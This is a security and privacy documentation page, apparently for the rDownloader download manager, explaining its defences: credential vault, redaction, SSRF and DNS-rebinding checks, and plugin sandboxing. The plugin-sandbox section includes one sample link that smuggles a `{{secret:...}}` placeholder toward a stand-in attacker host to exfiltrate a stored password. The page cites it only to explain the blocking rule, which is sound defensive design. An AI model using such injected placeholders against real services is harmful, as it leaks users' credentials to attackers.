# Security and privacy

rDownloader is local-first: it binds to `127.0.0.1:8710`, stores credentials encrypted, and sends
nothing anywhere you did not configure. This page collects the guarantees, and the places where
the design deliberately refuses to be convenient.

Signing in, sessions, tokens and permissions have their own page:
[Accounts, sessions and permissions](accounts-sessions-and-permissions).

## Local by default

- Binds **exclusively to `127.0.0.1`** unless told otherwise.
- The administrator login set up on first run can be switched off for use **on this computer
  only** — a deliberate choice, not the default. Only a request from this machine's loopback
  address that no proxy forwarded gets in without the password; every other machine still signs
  in.
- **Only names it knows.** Every request's host name is checked: IP addresses, `localhost` and the
  external URL's host always work, and so do names that exist only on the local network — a
  single label, `.local`, `.home.arpa` and `.internal`; other names only once they are listed under
  **Allowed host names**. A web page on a stranger's domain can therefore not reach the service by pointing its
  own name at `127.0.0.1` (DNS rebinding). See [Reverse proxy](reverse-proxy#allowed-host-names).
- Remote access is meant to go through a **TLS reverse proxy**. See [Reverse proxy](reverse-proxy).
- **There is no public multi-user or role management**, on purpose. Delegation is done with scoped
  tokens instead.

## The secret vault

Provider, proxy and NNTP credentials are **not stored as plaintext in SQLite**. They live in a
local vault encrypted with **XChaCha20-Poly1305**; the master key comes from the operating-system
keyring, with a private `0600` fallback file on Unix.

A settings row holds only a **reference** into the vault. What is in the vault is never returned by
the API, never written to a log or an event, and never placed in a backup exported without
secrets.

That includes:

- hoster and multihoster credentials,
- proxy credentials,
- NNTP passwords,
- remote-transfer logins (FTP, SFTP, WebDAV),
- notification target secrets,
- indexer API keys,
- the captcha solver API key,
- captured request bodies.

### Where an account's credential may go

A provider account's credential is attached to a download only for the hosts that provider
declares, and only over TLS:

- **A credential does not follow a redirect to a foreign host.** Which credential to send is
  decided again for the address the bytes actually come from, so an account's sign-in token never
  reaches a host a redirect led to. This
  covers the sign-in tokens of the cloud drives and the HTTP Basic pair that Seedr and Pixeldrain
  accounts send with their downloads.
- **A client secret is never sent as a token.** For providers where you register your own
  application, the account holds the client secret and the token the sign-in obtained side by
  side. A download always sends the token; an account whose sign-in has not produced one yet
  sends nothing rather than the secret.

**The same holds for authentication profiles.** The scope of an
[authentication profile](#authentication-profiles) is decided again for every address a request goes to — the first request and the transfer alike. A
redirect within the profile's scope keeps the header, a redirect out of it loses it, and a header
chosen for an `https` address is never sent over plain HTTP. Cookie profiles need no such check:
their cookies stay bound to their domain, which is checked on every request.

### The captcha solver key, specifically

It travels in the **request body** to the solver service and nowhere else — never in a URL. Solver
endpoints must be **absolute `https` URLs**, so a typo cannot put the key on the wire in clear.

## Captured browser downloads

**No credential headers are stored.** Cookies, `Authorization` and comparable headers are removed
in the extension and dropped again on the server, so they reach neither the database nor the API,
events or logs. Only an explicit allowlist of harmless headers is kept.

**The body of a form-based download is the one exception**, because reproducing the download is
impossible without it. It is encrypted into the vault the moment it arrives, is never returned by
any API, and is **not replayed until a person has approved that specific request**. Only its field
names and size are ever displayed.

The browser extension **does not read request bodies at all** and never sends one: a download the
page started with a `POST` is always left with the browser. The server side of the contract still
accepts a body, for a client that has one; the extension is simply not such a client. See
[Browser extension](browser-extension).

A repeated request is **confined to the addresses that were approved for it**. The approval can be
narrowed but never widened by a client, and the transfer verifies the address it actually reached
— so neither a credential header nor a body can arrive at a host nobody approved.

See [The LinkGrabber](linkgrabber) and
[Browser extension](browser-extension).

### A captcha answered in your browser

A widget captcha is answered on the hoster's own page, through the extension. **The token is never
stored, never shown in a notification and never logged**, in the extension or on the server, and
neither is anything else about a captcha: tab ids, origin grants and notification ids live in the
browser's session storage and never reach disk. The permission the extension asks for is that one
page's origin, and it is released when the tab closes.

### A session handed over from your browser

**Take over from browser** at a provider account asks the extension for the session your browser
holds at that hoster. The site is always the one the provider's plugin declares; neither a web
page nor the extension's popup can name another. Nothing is read until you press **Hand over this
session** in the popup, which is also when the browser asks for the `cookies` permission and that
one site — and both are given back after the read. Only cookies of that host, or of a domain above
it, leave the browser, only to your paired rDownloader, and the service refuses the whole set if a
single cookie lies outside the site. They are stored encrypted with the account, exactly as cookies
typed into it. A capture token can answer or decline such a request, never start one or choose the
account. See [Browser extension](browser-extension#handing-a-session-to-an-account).

### A file handed over from a site you allowed

For a site you allow in the extension's popup, an NZB, torrent or ZIP download goes to rDownloader
— in Firefox as the bytes the browser received, otherwise as the address with **exactly the cookies
the browser would send to it**. rDownloader fetches that address **once**, sends the cookies only to
its own scheme, host and port — a redirect elsewhere goes without them — and **keeps them nowhere**:
no cookie store, no row, no log line. Without a consent for the site nothing is handed over, and the
consent is revocable in the popup and the options page. The address, and every address a redirect
leads to, may be in your own network but never on this machine: a handed-over address cannot make
rDownloader request its own API. See
[Browser extension](browser-extension#files-from-a-site-you-allow).

## Fetching a page by rule

The rules that recognise release pages run inside the application, and the page they fetch is
attacker-chosen input. Four guarantees bound what such a run can reach:

- **The ban on private ranges is checked against the resolved address**, never against the name —
  and an IPv4 address hidden inside an IPv6 one is decoded and judged as the IPv4 address it is.
- **The address that was checked is the address that is dialled.** The name is not resolved a
  second time, so a record with a lifetime of zero cannot decide which host is actually reached.
- **Redirects are reported, not followed**, so every hop is checked here rather than by the HTTP
  client.
- **There is no JavaScript interpreter, and there will not be one.** Base64, hex, rot13,
  percent-encoding and concatenated string literals are decoded; what is genuinely a program ends
  as a refusal with a stable code.

## Authentication profiles

Reusable, per-domain credentials — browser session, HTTP Basic, Bearer, optional client
certificate — kept in the vault and selected per job.

A download that would send credentials is shown for approval first, stating **which category of
credential goes to which host**, and is confined to the addresses you approve.

### Where a cookie may go

A cookie is sent to the profile's own host, and to its subdomains only when the profile says
**include subdomains**. One rule decides this for everything that holds cookies — a profile, a
provider account's cookie session, a session handed over from the browser, and the cookie file
given to `yt-dlp` for a media download:

- **A cookie for a public suffix is refused.** A row set for `com`, or for `co.uk` in a profile for
  `example.co.uk`, would reach every site under that suffix. It is checked against Mozilla's
  Public Suffix List, built into the application rather than fetched, and nothing is stored: *A
  cookie is set for a public suffix such as com or co.uk*.
- **A cookie for a parent domain is accepted, but kept to the profile's host.** A browser hands a
  page its parent domain's cookies, so `.example.com` in a profile for `www.example.com` is
  normal — it goes to `www.example.com` only, not to every `*.example.com`.
- **A cookie for a foreign domain is refused** — *A cookie lies outside {host}; nothing was
  stored*.
- **A pasted `Cookie:` header** reaches the profile's host only, unless the profile includes
  subdomains.

**The check runs when the profile is saved**, not first when a download uses it, and again when
an edit moves the profile to another host or changes its subdomain setting. A refused save keeps
your input in the form and says what was wrong beneath it. In the `yt-dlp` cookie file, rows the
rule refuses are left out rather than failing the download.

## Redaction

Signed query parameters, `Authorization`, `Cookie` and secret-vault references are redacted
**centrally** — where a failure is stored and published, in REST error bodies, and in logs.

Parameter **names** survive, so support output stays readable, and the redaction is **idempotent**:
a value passing through several layers is not mangled further.

**For the stored log this happens before storage, not before display.** Every message and every
field value is redacted while the record is still being made, and a field whose *name* says it
holds a credential is replaced whole. So there is no second copy on disk carrying what the log
viewer does not show. A password inside an `ftp://user:password@host/` address goes with the
userinfo; a token in a query string is replaced while the parameter's name survives.

The test suite holds that line with canaries rather than trusting it: tokens, passwords in
addresses, AWS, Azure and Google signed-URL parameters, `Authorization` and `Cookie` values and
vault references are logged on purpose and then shown to be absent from the record, the database
and the API response.

## What leaves this machine, and when

Nothing, unless you sent it.

- **The diagnostic bundle is written to disk, never uploaded**, and only after you have seen an
  inventory of what it would hold and approved it. What it never contains, whatever the settings
  say: download file names and contents, credential-bearing URLs, and secrets of any kind.
- **The audit log is append-only** and is not exported anywhere by itself. You can export what a
  filter matched, deliberately.
- **Trace export over OpenTelemetry is off by default** and needs an endpoint you name.
- **Metadata enrichers are off by default**, because an enricher reaches a service outside this
  machine, and only links a plugin claims are sent at all.
- **The interface's icons are part of the build.** Every icon is bundled, and none is fetched
  from the internet, so the interface is complete without internet access.

See [Diagnostics and maintenance](diagnostics-and-maintenance).

## Links a document or a page proposes

A Metalink document, an NZB, a container file or a release page decides which addresses
rDownloader is asked to fetch — so none of them may point it at this machine. **A proposed link
never reaches a loopback address, the service's own address, a link-local or a cloud metadata
address**, and it reaches **your own network only when you handed the document over yourself**.

The rule holds all the way, not only at the online check: for the download itself, a mirror, an
NZB such a link names when it is queued, and FTP, SFTP and WebDAV connections. The address is
checked before the request and again when the connection opens; FTP and SFTP resolve the host once
and connect only to the addresses checked, and FTP ignores the address a passive-mode reply names.
yt-dlp, gallery-dl and streamlink are refused such an address before it is handed to them; what
they do afterwards is their own.

## Tracker URLs and peer addresses

**A private tracker's passkey never leaves the service.** Whether it sits in the userinfo, in a
query parameter or embedded as a path segment, it is replaced before the URL reaches the API, an
event or a log. The interface addresses a tracker by a **one-way id derived from it**, so an entry
can be kept, reordered or removed without ever seeing its credential. Web-seed and proxy URLs are
redacted the same way, and a tracker's own error text is truncated before it is shown.

**A tracker URL comes out of a `.torrent` and is therefore attacker-controlled input.** A scrape
resolves the host first and refuses loopback, link-local, unique-local, unspecified, broadcast and
multicast targets, and follows no redirects — a hostile torrent cannot use rDownloader to reach a
cloud metadata endpoint or a service bound locally. Private LAN ranges stay allowed, so a
self-hosted tracker keeps working.

**Peer addresses are personal data of third parties.** They are never written to a log and never
put into a persisted event, and the API masks them to their network prefix — IPv4 keeps three
octets, IPv6 the routing prefix, the port is dropped — unless an operator explicitly turns full
addresses on.

## Transport security

TLS through `rustls` with platform certificate validation, plus an optional **custom CA** under
**Settings → Network**.

A CA bundle that parses to nothing is **refused** rather than falling back to the public roots.

## The plugin sandbox

Plugins are signed WebAssembly components running in a resource-limited sandbox, with capability
grants declared per plugin and a strict network allowlist. **No WASI imports** are permitted in
distributed plugins.

**The allowlist holds for every hop of a redirect.** A plugin reaches only the hosts its manifest
names, or the one host a notification destination names. When a server the plugin may reach
answers with a redirect, the next address is checked before it is followed; a redirect off the
allowed hosts is refused and never requested, so the request — body included — cannot be passed on
to a host the plugin was never granted. `Authorization` and cookies are dropped on any change of
host besides.

Trust is per role — an application release, a plugin, the tool manifest, a repository index, the
site-rule pack — and a key trusted for one signs nothing under another. **A single bad package can
be withdrawn by its digest** without revoking the key that signed it, and both kinds of withdrawal
are recorded in the audit log.

**A plugin repository delivers; it vouches for nothing.** Its index is signed with a repository
key — compiled in for the official one, approved by its fingerprint for any other — and every
package it offers still has to verify under a plugin key you trust. A downloaded package must
match the index's size and digest, and its entry must name the package's real publisher, version
and permissions, or nothing is installed. An automatic update installs only under an already
trusted key and never grants a permission the installed version lacks; that one waits for your
review. See [Installing and trust](installing-and-trust#plugin-repositories).

Where a provider encrypts on the client, **the key never reaches the provider**: no request such a
plugin makes carries it, the application keeps it in the vault, decrypts the stream itself, and
nothing written down, logged, broadcast or displayed carries it.

### A credential placeholder counts only where the plugin wrote it

A plugin never holds a stored credential. It writes a placeholder such as `{{secret}}` into its
request, and the sandbox fills in the value on the way out, only for the hosts the plugin's
manifest allows. A placeholder inside a value the plugin copied from somewhere else must never be
filled in: a link like `https://evil.example/f?x={{secret:linksnappy_password}}` handed to a
LinkSnappy account would go to LinkSnappy with the account password in it, and LinkSnappy would
then fetch that address from whoever had made it; a TorBox remote job's address or magnet, or a
`.torrent` file, could carry the TorBox API key to a site or tracker the same way. Three rules
prevent it:

- **An address carrying a placeholder is refused.** A link, magnet or other address with `{{` in
  it — as written, or hidden under several layers of percent-encoding — never reaches a plugin.
  Resolving, link checks, folder crawling, stream transforms, remote jobs and transfers refuse it
  with the code `plugin.address_carries_marker`; a link check reports such a link as *unknown* and
  checks the rest of the batch. A placeholder in the address a plugin builds itself counts only
  where the plugin wrote it: a downloaded file called `{{secret}}.txt` is stored on a WebDAV
  destination under that name, not with the WebDAV credential in it.
- **Downloaded file content is never expanded.** Only a request body declared as a form or JSON,
  which is how sign-ins are written, is filled in — never an upload and never a `PUT`. A file
  containing `{{secret}}`, a `.torrent` included, is uploaded byte for byte.
- **Text from somewhere else in a notification cannot become a secret.** A package name, file
  name or feed title is somebody else's text; every `{` in it is shown as `❴` before a notifier
  plugin sees it.
  See [Braces in notification text](notifications#braces-in-notification-text).

See [Plugin overview](overview) and
[Installing and trust](installing-and-trust).

## File system

Downloads are confined to configured **storage roots** with validated paths. A storage root may
not be, contain or lie inside the data folder, the scripts folder, the vendor or tool folders or
the plugin folder, so a download can never become a script or a helper program rDownloader runs.
Watched folders refuse to escape their allowed directories through symlinks.

What a download brings along stays inside its package: a ZIP member, an SFV entry or a **PAR2
set** naming an absolute path or a `../` is refused — the PAR2 set is treated as unreadable and
repairs nothing. An archive password reaches the unpacker as a password, never as extra switches;
on Windows a password containing a `"`, which 7-Zip cannot receive, is not tried at all.

An `unrar` older than 6.12 or a 7-Zip older than 25.00 is never started, because both let a link
inside an archive write outside the destination; nothing lifts that floor (see [External
tools](external-tools#the-archive-tools-security-floor)). Every file an unpack writes must have
exactly one name, so a hard link to a file outside the extraction folder fails the unpack before
anything reaches the package (Linux and macOS).

User scripts and the programs post-processing starts — archive tools, ffmpeg, rclone — do not
inherit the service's environment: they get `PATH`, `HOME`, the temporary folder, time zone and
locale, and the values rDownloader sets for the run. A credential the service was started with
does not reach them. See [Post-processing](post-processing#what-a-script-inherits).

## Crash safety

Being interrupted mid-write costs time, not data — and the test suite proves it rather than
assuming it. The instant that matters, bytes on disk the database has not recorded yet, lasts
microseconds and cannot be hit by timing, so it is named as a **crash point** and a test stops the
code exactly there.

Each case asserts that no byte is counted as confirmed without having been fetched, that nothing
before a checkpoint is rewritten, and that the resumed file is byte-for-byte what an uninterrupted
download would have produced.

## Reporting a vulnerability

Through a **private vulnerability report** on GitHub: the repository's **Security** tab, then
**Report a vulnerability**. The security policy states what belongs
in a report, how long an acknowledgement realistically takes for a project with one maintainer,
and which version gets fixes — the most recent one, because a backport branch nobody tests is
worse than an honest "upgrade".

It also lists the things that **look** like findings and are not:

- the loopback-and-no-password first-run state,
- the administrator's ability to run scripts and install plugins,
- a rate limiter deliberately incapable of locking the owner out of their own service.

**Reference in the repository:**
[`SECURITY.md`](https://github.com/degoya/rDownloader/blob/main/SECURITY.md)

## Related pages

- [Accounts, sessions and permissions](accounts-sessions-and-permissions)
- [Reverse proxy](reverse-proxy)
- [Backup and restore](backup-and-restore)
- [Plugin overview](overview)
